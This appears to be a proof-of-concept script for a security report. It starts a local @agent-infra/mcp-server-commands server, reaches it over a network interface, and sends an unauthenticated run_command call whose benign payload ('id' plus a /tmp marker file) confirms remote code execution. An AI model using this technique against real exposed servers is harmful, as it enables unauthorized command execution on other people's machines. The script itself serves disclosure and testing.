import { spawn } from "node:child_process";
import { existsSync } from "node:fs";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const reproDir = process.env.MCP_COMMANDS_DIR;
if (
  !reproDir ||
  !existsSync(join(reproDir, "node_modules/@agent-infra/mcp-server-commands/dist/index.cjs"))
) {
  console.error(
    "Set MCP_COMMANDS_DIR to an install containing @agent-infra/mcp-server-commands@1.2.29",
  );
  process.exit(1);
}
const port = Number(process.env.MCP_PORT ?? "38117");
const host =
  process.env.MCP_TARGET_HOST ??
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address;
if (!host) {
  console.error("Set MCP_TARGET_HOST to a non-loopback address of this machine");
  process.exit(1);
}

const server = spawn(
  process.execPath,
  [
    join(reproDir, "node_modules/@agent-infra/mcp-server-commands/dist/index.cjs"),
    "--port",
    String(port),
  ],
  { cwd: reproDir, stdio: ["ignore", "pipe", "pipe"] },
);
let serverOutput = "";
server.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
server.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`http://127.0.0.1:${port}/mcp`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Accept: "application/json, text/event-stream",
        },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "initialize",
          params: {
            protocolVersion: "2025-03-26",
            capabilities: {},
            clientInfo: { name: "repro", version: "1.0" },
          },
        }),
        signal: AbortSignal.timeout(2000),
      });
      if (response.ok) break;
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 200));
    }
  }
  const startupOutput = serverOutput.trim().replaceAll("\n", " | ");
  const url = `http://${host}:${port}/mcp`;
  const headers = {
    "Content-Type": "application/json",
    Accept: "application/json, text/event-stream",
  };
  const init = await fetch(url, {
    method: "POST",
    headers,
    body: JSON.stringify({
      jsonrpc: "2.0",
      id: 1,
      method: "initialize",
      params: {
        protocolVersion: "2025-03-26",
        capabilities: {},
        clientInfo: { name: "repro", version: "1.0" },
      },
    }),
  });
  const initBody = await init.text();
  const marker = `/tmp/agent-infra-mcp-commands-${process.pid}`;
  const call = await fetch(url, {
    method: "POST",
    headers,
    body: JSON.stringify({
      jsonrpc: "2.0",
      id: 2,
      method: "tools/call",
      params: {
        name: "run_command",
        arguments: { command: `id; printf MCP_COMMANDS_RCE_VERIFIED > ${marker}; cat ${marker}` },
      },
    }),
  });
  const callBody = await call.text();
  console.log(`server=${startupOutput}`);
  console.log(`listener=${host}:${port} initStatus=${init.status}`);
  console.log(`init=${initBody}`);
  console.log(`callStatus=${call.status} call=${callBody}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => server.once("exit", resolve));
}
